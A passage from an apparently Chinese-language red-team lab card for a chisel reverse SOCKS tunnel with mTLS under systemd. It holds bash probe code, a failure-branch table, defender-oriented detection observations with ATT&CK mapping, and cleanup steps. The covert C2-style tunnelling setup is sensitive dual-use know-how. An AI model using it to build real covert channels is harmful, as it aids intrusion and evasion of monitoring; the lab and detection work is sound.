    emit_log "WARN" "mtls.reject" 3 "missing client certificate rejected as expected"
}

# probe_journal：在服务端最近日志中查找拒绝相关关键词；措辞随版本变化，只记提示不判失败。
probe_journal() {
    local jout
    jout="$(journalctl -u chisel-server -n 80 --no-pager 2>/dev/null || true)"
    if grep -qiE 'auth|denied|reject|invalid (user|credential)' <<<"$jout"; then
        emit_log "INFO" "journal.reject_log" 0 "server journal shows rejection-related entries"
    else
        emit_log "WARN" "journal.reject_log" 0 "no rejection keyword matched; inspect journalctl -u chisel-server manually"
    fi
}
```
条件：见卡头前提；`chisel-server` 与 `chisel-client` 已 `enable --now` 且处于 active，`chisel` 1.13.x 在 `/usr/local/bin/chisel`（或 `CHISEL_BIN`），运行用户可读客户端证书/私钥、CA 与服务端证书（建议 root，便于确认监听进程归属与 `journalctl`）；`timeout`/`ss`/`systemctl`/`curl`/`openssl`/`journalctl` 在 `PATH` 中；负向拒绝分支与日志措辞需按 1.13.x 实际输出核对。
检测/噪声：本段读取本地文件并调用 `systemctl`/`ss`/`journalctl` 与最多 4 次短时 `chisel client` 负向连接（3 次错误 `AUTH`、1 次无客户端证书），在流量与日志中表现为失败握手与认证拒绝；错误口令仅存在于子进程环境、不进 argv、不写日志；不停止或重启服务，不改动配置与证书。

### 13. `chisel-lab-probe.sh` 第 3/3 段：临时回环 HTTP 目标、经 SOCKS 正测与入口分发

本段实现探针后半主流程与入口：用全局变量保存临时 Python `http.server` 进程与目录，`cleanup_probe_http` 供 `EXIT` trap 与正常路径调用，保证失败分支也结束临时进程（只监听 `127.0.0.1:<LAB_HTTP_PORT>`）；`probe_tunnel` 经 `curl --socks5-hostname 127.0.0.1:<SOCKS_PORT>` 请求 `http://127.0.0.1:<LAB_HTTP_PORT>/` 并核对 `200` 与固定正文（`tunnel.ok`）；`main` 解析 `--config`、`--lab-http-port`、`--help`，依次调用配置读取、字段校验、指纹解析、服务/监听核对、负向拒绝、日志提示与正测，最后写 `probe.ok`。拼合第 1–3 段即完整探针脚本。

```bash
# chisel-lab-probe.sh 第 3/3 段：临时回环 HTTP 目标、经 SOCKS 正测与入口分发

# 临时 HTTP 目标的全局句柄：EXIT trap 在函数局部变量失效后仍要访问，故用全局变量保存。
PROBE_HTTP_PID=""
PROBE_HTTP_DIR=""

# cleanup_probe_http：结束临时 HTTP 目标并删除临时目录；可被 EXIT trap 与正常路径调用。
cleanup_probe_http() {
    if [ -n "$PROBE_HTTP_PID" ]; then
        kill "$PROBE_HTTP_PID" 2>/dev/null || true
        wait "$PROBE_HTTP_PID" 2>/dev/null || true
        PROBE_HTTP_PID=""
    fi
    if [ -n "$PROBE_HTTP_DIR" ]; then
        rm -rf -- "$PROBE_HTTP_DIR" 2>/dev/null || true
        PROBE_HTTP_DIR=""
    fi
}

# probe_tunnel：在 127.0.0.1:<LAB_HTTP_PORT> 临时起本机 HTTP 目标，再经反向 SOCKS 请求取 200。
# 端点只绑定回环且仅在探针存活期间提供静态正文；失败退 2（E_NET）或 3（E_VERIFY）。
probe_tunnel() {
    local dir pid code body i
    dir="$(mktemp -d)" || die 4 E_PERM "cannot create temp dir"
    PROBE_HTTP_DIR="$dir"
    # 写入固定标记正文，随后用状态码与正文共同确认请求确实经 SOCKS 到达目标。
    printf 'chisel lab ok\n' > "$dir/index.html" || die 4 E_PERM "cannot write index.html"
    python3 -m http.server "$LAB_HTTP_PORT" --bind 127.0.0.1 --directory "$dir" >/dev/null 2>&1 &
    pid=$!
    PROBE_HTTP_PID="$pid"
    # EXIT trap 确保任何失败分支都结束临时 HTTP 进程并删除临时目录。
    trap cleanup_probe_http EXIT
    # 最多等待约 2 秒让临时 HTTP 监听就绪，未就绪按依赖/端口问题退 2。
    for i in $(seq 1 20); do
        ss -lntH "sport = :$LAB_HTTP_PORT" 2>/dev/null | grep -Fq "127.0.0.1:$LAB_HTTP_PORT" && break
        sleep 0.1
    done
    ss -lntH "sport = :$LAB_HTTP_PORT" 2>/dev/null | grep -Fq "127.0.0.1:$LAB_HTTP_PORT" \
        || die 2 E_NET "temporary loopback HTTP target did not start"
    # 经 SOCKS5（由反向隧道送到客户端侧再回连目标）请求回环 HTTP；只记录状态码与正文比对结果。
    code="$(curl -sS --max-time 8 --socks5-hostname "127.0.0.1:$VAL_SOCKS_PORT" \
        -o "$dir/body.txt" -w '%{http_code}' "http://127.0.0.1:$LAB_HTTP_PORT/" 2>/dev/null || true)"
    [ "$code" = "200" ] || die 2 E_NET "SOCKS request did not return HTTP 200"
    body="$(cat "$dir/body.txt" 2>/dev/null || true)"
    grep -Fq 'chisel lab ok' <<<"$body" || die 3 E_VERIFY "unexpected HTTP body through SOCKS tunnel"
    # 正常路径也立即清理临时目标，不等待脚本退出。
    cleanup_probe_http
    emit_log "INFO" "tunnel.ok" 0 "SOCKS request through chisel returned HTTP 200 with expected body"
}

# main：解析参数、读取配置、校验后按「服务与监听 -> 负向拒绝 -> 日志提示 -> 正测」顺序执行。
main() {
    local cfg_file="$DEFAULT_CONFIG" explicit=0 fp
    LAB_HTTP_PORT="$DEFAULT_LAB_HTTP_PORT"
    # 仅接受本卡列出的选项；--help 不读配置、不写文件、不访问网络。
    while [ "$#" -gt 0 ]; do
        case "$1" in
            --help|-h) print_help; return 0 ;;
            --config) [ "$#" -ge 2 ] || die 1 E_ARG "--config requires a value"
                cfg_file="$2"; explicit=1; shift 2 ;;
            --lab-http-port) [ "$#" -ge 2 ] || die 1 E_ARG "--lab-http-port requires a value"
                LAB_HTTP_PORT="$2"; shift 2 ;;
            *) die 1 E_ARG "unknown option: $1" ;;
        esac
    done
    # 导出临时 HTTP 端口供 validate_probe_config 与 probe_tunnel 使用。
    export LAB_HTTP_PORT
    load_probe_config "$cfg_file" "$explicit"
    validate_probe_config
    fp="$(resolve_fingerprint)"
    check_services
    check_socks_listener
    probe_auth_reject "$fp"
    probe_mtls_reject "$fp"
    probe_journal
    probe_tunnel
    emit_log "INFO" "probe.ok" 0 "chisel lab dynamic probe passed"
    printf 'E_OK: services, listeners, negative rejections and SOCKS tunnel verified\n'
}

# 仅直接执行本脚本时进入 main；被其他靶场脚本 source 时只导出函数，不触发探测。
if [[ "${BASH_SOURCE[0]}" == "$0" ]]; then
    main "$@"
fi
```
条件：见卡头前提；`chisel-server` 与 `chisel-client` 已 `enable --now` 且处于 active，`chisel` 1.13.x 在 `/usr/local/bin/chisel`（或 `CHISEL_BIN`），运行用户可读客户端证书/私钥与 CA（建议 root，便于确认监听进程归属与 `journalctl`）；`<LAB_HTTP_PORT>`（默认 `8080`）在 `127.0.0.1` 上空闲且不同于 `<CHISEL_PORT>`、`<SOCKS_PORT>`；错误 `AUTH` 与缺证书两次负向测试、`journal.reject_log` 关键词匹配与经 SOCKS 的 200 均需在隔离靶场按 1.13.x 实际输出核对。
检测/噪声：探针在短时间内新增 4 次负向 TLS 连接尝试（3 次错误 `AUTH`、1 次无客户端证书）与 1 次经 SOCKS 的回环 HTTP 访问，在流量与日志中表现为可预期的失败握手与访问；临时 HTTP 服务只绑定 `127.0.0.1:<LAB_HTTP_PORT>` 并随探针退出结束；错误口令仅在被测子进程环境中，不进 argv、不写日志；`probe.ok` 仅在全部检查通过后出现。

## 预期行为与失败分支

下表覆盖静态校验、动态探针与运行期主要分支；退出码/短码按 D02 第 5.1 节，`rc` 为 JSONL 记录字段，负向分支的 `rc=4`/`rc=3` 是分类值而非脚本进程退出码。动态探针的日志措辞、`auth.reject`/`mtls.reject` 的具体失败转储与指纹格式属 chisel 版本相关项，需要按「对应检测观测」与本节末尾说明在隔离靶场复核。

| 情况 | 预期行为 | 退出码 / rc | 短码与日志 |
| --- | --- | --- | --- |
| `chisel-lab-setup.sh --help` 或 `chisel-lab-probe.sh --help` | 只打印用法，不读配置、不写文件、不访问网络 | 0 | `E_OK`（无 JSONL） |
| `cert` 首次运行（root，且已有系统用户 `chisel`） | 生成测试 CA（30 天）、服务端/客户端证书、0600 私钥，打印冒号分隔与去冒号小写指纹，验证两条证书链 | 0 | `E_OK`；`cert.ok`（非 root 或未 chown 时另有 `cert.owner` WARN） |
| `cert` 再次运行且未传 `--force` | 拒绝覆盖已有证书与私钥，原文件保持不变 | 1 | `E_ARG`；`fatal` |
| `render`（模板齐全、已导出 `CSKF_CHISEL_PASS`） | 写入 `./out` 四份文件，`users.json`/`client.env` 为 0600、单元 0644，无残留 `<...>`；指纹空时从 `<SERVER_CERT>` 计算 | 0 | `render.ok` |
| `render` 缺口令或口令不符合 12–128 字符集 | 拒绝渲染，不写出口令 | 1 | `E_ARG`；`fatal` |
| `validate --skip-systemd-verify`（尚未安装到 `/etc`） | 核对版本与旗标、渲染产物与权限、`restrict` 精确锚定、`client.env`、证书链/私钥/SAN/指纹、系统用户，跳过 `systemd-analyze verify` | 0 | `flag.ok`、`authfile.ok`、`unit.text`、`cert.check`、`unit.verify`（WARN，跳过）、`validate.ok` |
| `validate`（已安装 `/etc/chisel/users.json` 与 `/etc/chisel/client.env`） | 在上一行基础上执行 `systemd-analyze verify` 并检查文本约束，通过后写 `validate.ok` | 0 | 同上，`unit.verify` 为 INFO |
| `systemd-analyze verify` 报告单元语法/路径问题 | 转发诊断到 stderr，拒绝通过；先用 `--skip-systemd-verify` 修文本再重跑 | 3 | `E_VERIFY`；`fatal` |
| `probe`（两单元 active、证书与指纹正确、回环 HTTP 端空闲） | 核对服务与两个监听；3 次错误 `AUTH` 均被拒、缺客户端证书被拒；日志命中拒绝关键词；经 SOCKS 取回 200 与固定正文，退出前清理临时 HTTP 目标 | 0 | 进程 `E_OK`；`service.ok`、`socks.listen`、`auth.reject`×3（WARN，`rc=4`）、`mtls.reject`（WARN，`rc=3`）、`journal.reject_log`、`tunnel.ok`、`probe.ok` |
| 错误 `AUTH` 被服务端**接受**（认证未生效或客户端配置绕过了校验） | 探针按验证失败处理；同时服务端不应出现该用户成功连接记录 | 3 | `E_VERIFY`；`fatal`；此前无对应 `auth.reject` |
| 无客户端证书的连接被接受（`--tls-ca` 未生效或服务端未要求 mTLS） | 探针按验证失败处理；检查服务端单元是否漏写 `--tls-ca` 与证书路径 | 3 | `E_VERIFY`；`fatal` |
| `client.env` 中 `AUTH` 正确、运行中客户端被服务端拒绝（口令不一致） | 客户端认证失败退出，`Restart=on-failure`/`RestartSec=5` 形成约每 5 秒重连与重复握手；服务端 journal 出现认证失败 | 服务端拒绝（运行期非脚本） | 客户端 journal 报错与重启计数；`validate` 会提前以 3 失败（`E_VERIFY`，`authfile.ok` 缺失）；探针若发现单元非 active 退 2（`E_INTERNAL`） |
| 运行中被要求 mTLS 但客户端证书不被 `<CLIENT_CA>` 信任 | TLS 握手失败（不被信任的客户端证书），客户端退出并重启循环；服务端记录 TLS/证书错误 | 运行期拒绝 | 客户端与服务端 journal 错误；`validate` 以 3 失败（`E_VERIFY`，`cert.check` 失败）；探针 `mtls.reject` 仅针对**不带**证书连接，不覆盖此分支 |
| `users.json` 的 `restrict` 不匹配 `R:127.0.0.1:<SOCKS_PORT>`（如写宽泛 `R:` 或无锚定） | `validate` 在 Python 解码后精确比较失败；若绕过校验启动，服务端拒绝该条目或按过宽规则放行（危险配置） | 3 | `E_VERIFY`；`fatal`（`authfile.ok` 不出现） |
| `users.json` 中 `restrict` 只写单反斜杠 `\.`（非法 JSON 转义）或写成未转义 `.` | 单反斜杠使 JSON 解析失败，`validate` 退 3；未转义 `.` 可被正则当通配符，`validate` 比较解码值不等于 `^R:127\.0\.0\.1:<SOCKS_PORT>$` 也退 3 | 3 | `E_JSON`（非法转义）或 `E_VERIFY`（解码值不符）；`fatal`；若绕过校验，`chisel server` 启动读取 authfile 失败并重启循环 |
| 客户端单元 `ExecStart` 写入 `--auth` 或 `--auth=...` | `validate` 以正则拒绝；若手工绕过，口令进入 `ps`/`/proc/<pid>/cmdline` 与 `systemctl show` 可见属性 | 3 | `E_VERIFY`；`fatal` |
| `AUTH` 与 `users.json` 口令不一致、或用户名/口令格式不合法 | `validate` 比对 `client.env` 与 `users.json` 失败；格式越界在渲染前退 1 | 3 / 1 | `E_VERIFY`（不匹配）；`E_ARG`（格式越界）；`fatal` |
| `<SERVER_FINGERPRINT>` 显式给出但与 `<SERVER_CERT>` 不符 | `validate` 归一化去冒号转小写后比较失败；运行中客户端因指纹固定不符拒绝握手并重启循环 | 3 | `E_VERIFY`；`fatal`；运行期客户端 journal 报证书/指纹错误（措辞随版本） |
| `users.json`、`client.env`、服务端或客户端私钥权限非 0600 | `validate` 拒绝并报告实际权限；服务仍可能被 systemd 以 root 读取，但策略校验不通过 | 4 | `E_PERM`；`fatal` |
| 缺少 `/usr/local/bin/chisel`（或 `CHISEL_BIN` 不可执行） | `validate` 退 2；`probe` 同退 2；不执行 `systemd-analyze verify` | 2 | `E_INTERNAL`；`fatal` |
| `chisel --version` 不含 `1.13.` | `validate` 拒绝，要求原版 1.13.x | 3 | `E_VERSION`；`fatal` |
| `chisel server --help` 或 `client --help` 缺清单旗标 | `validate` 指出缺失旗标并拒绝；先核对版本或构建来源 | 3 | `E_VERIFY`；`fatal` |
| 系统用户 `chisel` 不存在 | `validate` 在最后一步拒绝，要求先创建 nologin 系统用户 | 1 | `E_ARG`；`fatal` |
| `<CHISEL_PORT>` 被占用或服务端启动失败 | `chisel-server` 退出并每 5 秒重启；`probe` 发现服务非 active 或端口未监听即失败 | 运行期失败；探针 2 | `chisel-server` journal 地址占用/启动错误；探针 `E_INTERNAL` 或 `E_NET`；`fatal` |
| 客户端先于服务端启动或服务端不可达 | 客户端连接失败并按 `Restart=on-failure` 循环重试；`probe` 要求两单元 active 后才会继续 | 运行期失败；探针 2 | 客户端 journal 连接错误与重启；探针 `E_INTERNAL`；`fatal` |
| `<C2_HOST>` 写成公网/非私网 IPv4 | 渲染前 `validate_config` 拒绝；`probe` 读取配置时也拒绝 | 1 | `E_ARG`；`fatal` |
| `chisel-lab.json` 语法错、含 BOM、重复键或顶层非对象 | 配置读取阶段拒绝，不产生任何渲染/探测副作用 | 3 | `E_JSON`；`fatal` |
| `--config <path>` 指向不存在的文件 | 明确拒绝而非静默回退默认值 | 1 | `E_ARG`；`fatal` |
| 端口字段类型错误（布尔/对象/数组）或字符串字段非字符串 | JSON 层拒绝并报告字段名（不输出其他字段值） | 3 | `E_VERIFY`；`fatal` |
| `probe` 找不到 `127.0.0.1:<SOCKS_PORT>` 监听 | 说明条目未建立（`--reverse`/`--socks5` 缺失、ACL 拒绝、客户端重连中）或端口被其他进程占用 | 2 | `E_NET`；`fatal`；非 root 或占用他人的监听会先被地址检查区分 |
| 监听存在但 root 下进程名不含 `chisel` | 视为监听归属不符，避免误把其他服务当隧道 | 3 | `E_VERIFY`；`fatal` |
| `probe` 的 3 次错误 `AUTH` 或 mTLS 负向测试超时（`timeout` 返回 124） | 不视作明确拒绝，要求查看服务端日志与防火墙后重试 | 2 | `E_TIMEOUT`；`fatal` |
| `curl` 经 SOCKS 非 200、连接失败或正文不符 | 区分隧道不通（200 缺失）与响应异常（正文不匹配） | 2 / 3 | `E_NET`（非 200/失败）或 `E_VERIFY`（正文不符）；`fatal` |
| `<LAB_HTTP_PORT>` 被占用或低于 1024/与 chisel 端口相同 | 参数校验或临时 HTTP 启动检查失败 | 1 / 2 | `E_ARG`（校验）或 `E_NET`（未能启动）；`fatal` |
| `chisel-lab-probe.sh` 在已通过静态校验但证书/指纹被替换后运行 | 负向测试可能先在 TLS 层失败而被误读成 `auth.reject`/`mtls.reject` | 视分支 | 探针不会校验服务端证书与配置一致性，运行时须先重跑 `validate`；记录仅作动态观测 |
| `cleanup` | 删除 `./out` 四文件与本卡生成的证书/私钥/CA 材料（含 `ca.key`、`ca.srl`），不触碰已安装的 systemd 单元与 `/etc` 文件 | 0 | `E_OK`；`cleanup.ok` |
| `cleanup` 遇到空路径/根目录或删除被拒 | 拒绝危险路径，不执行递归删除；权限问题报错 | 1 / 4 | `E_ARG`（不安全路径）或 `E_PERM`（删除失败）；`fatal` |

说明与复核要点：

1. `validate` 的日志顺序为 `flag.ok` → `authfile.ok` → `unit.text` → `cert.check` → `unit.verify` → `validate.ok`；任一步 `die` 后只出现 `fatal`，不出现后续事件。`render.ok`、`cert.ok`、`cleanup.ok` 各自只在其子命令成功时出现。
2. 探针的负向分支以「进程非 0 且非 124」判断拒绝，**不解析 chisel 具体错误文本**；这是为了容忍版本措辞差异，也意味着若 TLS 证书、指纹或网络本身已坏，会先失败在该层。因此运行探针前应先让 `chisel-lab-setup.sh validate` 通过，必要时检查 `journalctl -u chisel-server` 区分认证拒绝、ACL 拒绝与 TLS 拒绝。
3. chisel 对认证失败、ACL 拒绝、证书校验失败、重复握手的具体日志措辞与退出行为（含客户端是否在内部重试而非立即退出）在 1.13.x 不同构建间可能不同；本卡按「失败后退出由 systemd 约每 5 秒拉起」的单元配置描述观测，实际以隔离靶场 `journalctl -u chisel-server`、`journalctl -u chisel-client` 与 `systemctl status` 为准并回填本节。
4. `--authfile` 对象形式、`users.json` 中用户口令加盐/哈希存储（如有）、`--fingerprint` 接受冒号/无冒号/大小写形式、`AUTH` 环境变量是否在 1.13.x 全平台客户端生效，均以 `chisel server --help`、`chisel client --help` 与启动日志复核；若当前构建期望不同格式，通过 `CSKF_SERVER_FINGERPRINT` 显式传入归一化后的值并同步更新 `validate` 的比较口径。
5. `Restart=on-failure` 的重启循环是双刃剑：它产生重复握手与连续失败日志，便于检测，但也会在错误配置下持续制造噪声；排障时先 `systemctl stop chisel-client` 再修配置，避免长时间刷屏。

## 对应检测观测

以下观测面面向防守方：在隔离靶场中可按「流量—主机进程—文件/权限—journald—探针自产日志」分层采集并与本卡配置位点对齐。库内 `C2流量与协议特征/检测映射.md` 与 `控制通道审计隔离与停止条件.md` 目前**没有 chisel 专用条目**（此前已按关键词核对），因此下表的规则名、阈值与告警级别均标注「规则名与阈值写卡时回填」；本卡为 `文档核对`，未在实机采包、抓流程或读取 journald，表内特征来自 chisel 1.13.x 公开协议/旗标约定与 systemd/OpenSSL 配置语义，不当作实测指纹。

| 观测面 | 观测对象与特征 | 采集来源 | 本卡对应配置位点 | 判读与误报 |
| --- | --- | --- | --- | --- |
| TLS 客户端证书与长连接 | 客户端出示由测试 CA 签发的客户端证书（CN 为 `<CHISEL_USER>`、EKU `clientAuth`），服务端以 `--tls-ca <CLIENT_CA>` 要求并校验；连接建立后长时间保持而非请求-断开；服务端证书 SAN 为 `IP:<C2_HOST>` | TLS/网络流量日志（如 Zeek `ssl.log`/`x509.log`、交换机镜像抓包经 Wireshark/tshark 提取证书与 JA3/JA4）、终端防护与 NDR | 服务端 `--tls-cert/--tls-key/--tls-ca`；客户端 `--tls-ca/--tls-cert/--tls-key` | mTLS 常用于合法内部服务，不能仅凭客户端证书告警；测试 CA 的 CN/O/有效期短（30 天）、自签根与异常 SAN 可作为靶场识别点。每条 TLS 连接的 JA3/JA4、ALPN 与 SNI 需实机回填；规则名与阈值写卡时回填 |
| WebSocket/SSH 混合特征 | TLS 之上先完成 HTTP/1.1 WebSocket 升级（`Upgrade: websocket` 及版本/子协议头），再在二进制帧内出现 `SSH-2.0-...` banner、KEXINIT 与多路复用通道；不解密只能看到 TLS 与应用数据包长/方向，解密/终止后可看到两层协议叠加 | 可终止或镜像 TLS 的测试代理、Web 代理日志、Wireshark 解密会话、IDS 的 HTTP/SSH 规则 | chisel 协议本身（本卡未改协议）；观测点放在靶场自建反向代理或抓包机 | 独立 SSH 服务也出现 SSH banner，但「WebSocket 升级后紧接 SSH 握手」的组合较特殊；若使用 CDN/WAF 终止 TLS 需确认其日志保留 Upgrade 头。库内无对应规则，规则名与阈值写卡时回填 |
| 固定 `--keepalive 25s` 心跳 | 空闲隧道约每 25 秒出现一次保活帧/小包，周期固定、抖动小；短时间连续失败重连时伴随 5 秒级重复 TLS 握手 | 长时抓包/NetFlow 时间序列、Zeek 连接时长与包间隔统计 | 服务端单元显式 `--keepalive 25s`；客户端继承 1.13.x 默认 25 秒 | 其他长连接（HTTP/2 PING、WebSocket ping、VPN 保活）也有周期流量，应按「TLS 长连接 + 约 25 秒周期 + 小包」组合判断；服务端被重写旗标后周期会变，先核对命令行。规则名与阈值写卡时回填 |
| 认证失败日志与重复握手 | 错误 `AUTH` 时服务端 journal 出现认证失败/拒绝关键词；客户端退出并由 systemd 每 5 秒重启，形成连续 TLS 握手与失败日志；`SyslogIdentifier=chisel-server`/`chisel-client` 便于过滤 | `journalctl -u chisel-server`、`journalctl -u chisel-client`、`systemctl status` 的重启计数、集中式 journald/SIEM | `Restart=on-failure`、`RestartSec=5`、`SyslogIdentifier`；`users.json` 与 `client.env` 的 `AUTH` | 正常服务也可能因网络抖动重连；连续 5 秒周期的失败握手与同一源/目的重复出现更具提示性。探针会主动制造 3 次认证失败和 1 次无证书失败，排障时先按时间对齐 `chisel_lab` JSONL。日志措辞随版本，规则名与阈值写卡时回填 |
| 服务端 `127.0.0.1:<SOCKS_PORT>` 监听 | 服务端主机出现仅绑定回环的 SOCKS5 监听，属主为 `chisel` 服务进程；客户端主机通常不出现该监听；端口与客户端 `R:<SOCKS_PORT>:socks`、`restrict` 端口一致 | `ss -lntp`/`netstat` 周期快照、EDR 进程—套接字关联、auditd 执行事件 | `--reverse --socks5`、客户端反向条目、`users.json` 的 `restrict` | 本机代理软件、开发工具也会监听回环 SOCKS；需要结合进程名、父进程 systemd unit 与配置路径。非 root 的 `ss -lntp` 可能不显示进程名，探针会以 WARN 提示；规则名与阈值写卡时回填 |
| 进程命令行中的 `chisel` 与证书路径 | `/proc/<pid>/cmdline`、`ps -ef` 可见 `/usr/local/bin/chisel server ... --authfile /etc/chisel/users.json --tls-cert ... --tls-key ... --tls-ca ...` 或 `client ... --tls-ca ... --tls-cert ... --tls-key ... --fingerprint ... https://<C2_HOST>:<CHISEL_PORT> R:<SOCKS_PORT>:socks`；不含 `--auth` 与口令 | 进程执行遥测（auditd/EDR）、`/proc/<pid>/cmdline`、systemd unit 与 `systemctl show` | 服务端/客户端 `ExecStart`（`AUTH` 改由 `EnvironmentFile=/etc/chisel/client.env` 注入） | 命令行含 chisel 与 `/etc/chisel/certs/...` 是强线索，但正常运维也可能使用 chisel；镜像改名/自定义路径可规避名称匹配，应以行为组合判断。`/proc/<pid>/environ` 在 root 或同服务用户下仍可读到 `AUTH`，需限制低权限用户与日志读取；规则名与阈值写卡时回填 |
| 敏感文件与权限 | `/etc/chisel/users.json`、`/etc/chisel/client.env`、`server.key`、`client.key` 应为 0600，属主为 root 或 `chisel`；测试 CA 证书的 `CN`、有效期与签发关系可识别自建 CA | 文件完整性/权限审计（auditd、AIDE、配置管理基线）、`stat -c '%a %U:%G'` 专项检查 | `EnvironmentFile`、`umask 077`、`UMask=0077`、`chisel-lab-setup.sh cert/render` 权限设定 | 口令与私钥只存在文件中，权限放宽或进入备份/日志是独立风险；检测侧应把「0600 变宽」「复制到用户可读目录」纳入审计。规则名与阈值写卡时回填 |
| 探针自产活动 | 运行 `chisel-lab-probe.sh` 产生 4 次失败 TLS 尝试、日志拒绝提示与一次经 SOCKS 的回环 HTTP 请求；`chisel_lab` JSONL 记录 `service.ok`/`socks.listen`/`auth.reject`×3/`mtls.reject`/`journal.reject_log`/`tunnel.ok`/`probe.ok` | 本机 JSONL、同一时段的 IDS/EDR 告警、journald | `chisel-lab-probe.sh` 与 `<LAB_HTTP_PORT>` | 靶场中若同时运行检测规则，这些活动可能触发告警；应通过时间、会话来源与自建 `chisel_lab` 事件区分主动探针与真实异常。规则名与阈值写卡时回填 |

ATT&CK 对应与回填说明：

- **T1572 — Protocol Tunneling**（<https://attack.mitre.org/techniques/T1572/>）：客户端通过 `https://<C2_HOST>:<CHISEL_PORT>` 的 TLS/WebSocket 长连接请求 `R:<SOCKS_PORT>:socks`，服务端开本地 SOCKS 并把连接经隧道送回客户端侧，体现协议封装与隧道化；编号与名称仅作出处标注。
- **T1573.002 — Encrypted Channel: Asymmetric Cryptography**（<https://attack.mitre.org/techniques/T1573/002/>）：TLS 握手使用非对称证书（服务端叶证书、客户端证书与自建测试 CA）并叠加指纹固定，属于非对称加密通道；如后续观测到对称会话细节，仍归入该子技术而非新增编号。
- 库内检测映射与审计停止条件文档当前无 chisel 专用规则条目；若靶场要落成具体规则，应回填：规则名/编号、`<C2_HOST>`/端口阈值、25 秒心跳容差、5 秒重启循环计数窗口、TLS 证书 CN/SAN/签发者匹配表达式、命令行与文件路径匹配表达式、严重级别与放行清单，并注明基于本卡 `文档核对` 仍需实机校准。
- 易误报与盲区：合法 mTLS 内部服务、正常 WebSocket 业务、其他隧道工具、健康检查与 TLS 扫描器均可能触发部分特征；全流量加密且不终止 TLS 时只能看到证书/长连接/包长周期，需结合主机侧进程、命令行与监听归属；把 `chisel` 改名、改证书路径或调大 `--keepalive` 会改变单一特征的命中，防守应组合观测而非依赖单条规则。

## 清理与回滚

在已授权隔离靶场按下列顺序逆序回滚；若靶场使用虚拟机/快照，可直接恢复快照并跳过手工删除，但需确认无残留进程与监听。以下命令只针对本卡创建的 `chisel-server`/`chisel-client` 单元、`/etc/chisel` 测试材料与 `chisel` 服务用户，不要在共享或生产主机执行。

- 停止并禁用服务：`sudo systemctl disable --now chisel-client chisel-server`，随后 `sudo systemctl reset-failed chisel-client chisel-server 2>/dev/null || true` 清除失败计数，避免 `Restart=on-failure` 在删除文件期间反复拉起。
- 移除单元并重载：`sudo rm -f /etc/systemd/system/chisel-server.service /etc/systemd/system/chisel-client.service`，执行 `sudo systemctl daemon-reload`；如曾在同机临时加 `After=chisel-server.service` 等覆盖，一并删除 `/etc/systemd/system/chisel-*.service.d/`（仅删本卡创建项）。
- 删除测试配置与证书：`sudo rm -f /etc/chisel/users.json /etc/chisel/client.env`；`sudo rm -f /etc/chisel/certs/server.crt /etc/chisel/certs/server.key /etc/chisel/certs/client.crt /etc/chisel/certs/client.key /etc/chisel/certs/ca.crt /etc/chisel/certs/ca-client.crt /etc/chisel/certs/ca.key /etc/chisel/certs/ca.srl`；如 `/etc/chisel` 与 `/etc/chisel/certs` 为空且确为本卡创建，再 `sudo rmdir /etc/chisel/certs /etc/chisel`（非空时保留并人工核对）。
- 清理 staging 产物：在卡文件所在工作目录运行 `bash chisel-lab-setup.sh cleanup`（按默认或 `--config` 路径删除 `./out` 四文件与本卡生成的证书材料，不停止服务）；再删除 `chisel-lab.json`（若从临时副本运行）、四份 `.in` 模板副本、日志/抓包副本与临时目录，不提交口令、`users.json`、`client.env` 或私钥。
- 清除环境变量：`unset CSKF_CHISEL_PASS CSKF_CHISEL_USER CSKF_CHISEL_PORT CSKF_SOCKS_PORT CSKF_C2_HOST CSKF_SERVER_CERT CSKF_SERVER_KEY CSKF_CLIENT_CA CSKF_CLIENT_CERT CSKF_CLIENT_KEY CSKF_CA_PEM CSKF_SERVER_FINGERPRINT CSKF_LAB_CONFIG_EXPLICIT LAB_HTTP_PORT CHISEL_BIN`；检查 `~/.bash_history` 中是否曾意外输入真实口令并清理对应会话记录。
- 删除靶场二进制与用户（仅本卡安装/创建时）：`sudo rm -f /usr/local/bin/chisel`（若该路径由本靶场安装）；`sudo userdel chisel`（若为用户创建且无其他用途；服务停止后再执行），并移除为本卡添加的防火墙限制规则（例如仅允许回环访问 `<CHISEL_PORT>` 的临时规则）。
- 复验无残留：`pgrep -af chisel` 应无输出；`ss -lntp | grep -E ':(8443|1080|8080)\b'`（按 `<CHISEL_PORT>`、`<SOCKS_PORT>`、`<LAB_HTTP_PORT>` 实际值替换）应无对应监听；`systemctl status chisel-server chisel-client` 应无单元；`stat -c '%a %n' /etc/chisel/users.json /etc/chisel/client.env` 报不存在；`systemctl is-active chisel-server chisel-client` 返回 inactive/unknown。快照回滚时同样按上述命令复验无残留监听、进程与 `/etc/chisel` 文件。
- 仓库侧：仅保留本卡 Markdown；不提交 `./out`、`chisel-lab.json`、证书/私钥、JSONL 日志、抓包与真实凭据。若曾创建临时文件，确认已删除且 `git status` 不显示未跟踪的敏感材料。

## 来源与许可

### 库内文件

- 规范与交接：[数据契约](../../../../../项目文档/数据契约.md)（「代码卡」卡头、分段、构建/校验与收尾四节）、[写作规范](../../../../../项目文档/写作规范.md)、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与分段注释细则）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-105 需求行；本次按任务限制只写卡文件，未更新认领状态，未改目录 `README.md`）。
- 目录与入口：[代码卡 README](../README.md)（`隧道/` 目录约定与 R-C2X-105 登记行）、[代理、隧道与出口选择入口](../../../网络与内网移动/横向移动机制/场景入口/代理与隧道选择.md)、[隧道与转发](../../../协议命令卡/隧道与转发.md)。
- 同主题命令卡：[chisel TCP/SOCKS 隧道](../../../../身份权限/凭据获取与身份攻击/命令卡/补充工具/chisel.md)（chisel 1.13.x 的 `--auth`、`--authfile`、`R:` 反向条目与 `--reverse` 仅服务端等约定）；同目录代码卡：[frp隧道与系统服务封装](frp隧道与系统服务封装.md)（systemd 单元与证书封装排版、四层配置与自检组织参考）。
- TLS/通道机制对照：[自签测试CA与校验](../transport/自签测试CA与校验.md)、[mTLS双向证书通道](../transport/mTLS双向证书通道.md)、[WebSocket服务端与子协议](../transport/WebSocket服务端与子协议.md)、[SOCKS5_CONNECT客户端](../transport/SOCKS5_CONNECT客户端.md)、[TLS指纹与ALPN_SNI配置](../transport/TLS指纹与ALPN_SNI配置.md)、[流量填充与心跳归一化](../transport/流量填充与心跳归一化.md)（库内对照材料，本卡未照搬其实现或阈值）。
